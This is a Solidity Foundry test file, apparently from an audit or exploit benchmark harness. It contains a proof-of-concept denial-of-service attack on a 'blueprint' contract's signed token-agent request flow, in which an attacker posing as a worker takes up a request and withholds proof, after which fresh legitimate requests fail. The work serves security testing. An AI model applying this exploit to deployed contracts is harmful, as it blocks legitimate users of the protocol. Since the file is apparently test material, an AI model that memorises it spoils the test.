// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L10_r1 is ExhibitHarness {
    bytes4 private constant CREATE_AGENT_WITH_TOKEN_WITH_SIG =
        bytes4(keccak256("createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)"));

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address signer = vm.addr(0xA11CE);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _probeSignedRequest(
        bytes32 projectId,
        string memory base64Proposal,
        string memory serverURL,
        address relayer
    ) private returns (bool) {
        (bytes memory sig, ) = generateSignature(projectId, base64Proposal, serverURL);
        bytes memory data = abi.encodeWithSelector(
            CREATE_AGENT_WITH_TOKEN_WITH_SIG,
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            address(mockToken),
            sig
        );
        vm.prank(relayer);
        return _probe("signedTokenAgentRequest", address(blueprint), data);
    }

    function _createAttackRequest(
        bytes32 projectId,
        string memory base64Proposal,
        string memory serverURL,
        address relayer
    ) private returns (bytes32 requestID) {
        (bytes memory sig, ) = generateSignature(projectId, base64Proposal, serverURL);
        vm.prank(relayer);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            address(mockToken),
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();

        address attacker = address(0xA77AC);
        _attacker(attacker);

        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";
        address relayer = address(0xB0B);

        // Legitimate signed token-agent request must succeed before the attack.
        bytes32 projectBefore = keccak256("projectBefore");
        bool okBefore = _probeSignedRequest(projectBefore, base64Proposal, serverURL, relayer);
        assertTrue(okBefore, "before probe failed");

        // Relayer submits a signed token-agent request; malicious worker picks it up.
        bytes32 projectAttack = keccak256("projectAttack");
        bytes32 requestID = _createAttackRequest(projectAttack, base64Proposal, serverURL, relayer);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectAttack, requestID);

        // Fresh legitimate signed token-agent request after the worker withholds proof.
        bytes32 projectAfter = keccak256("projectAfter");
        bool okAfter = _probeSignedRequest(projectAfter, base64Proposal, serverURL, relayer);
        assertFalse(okAfter, "DoS did not occur: fresh signed token-agent request still succeeds");
    }
}
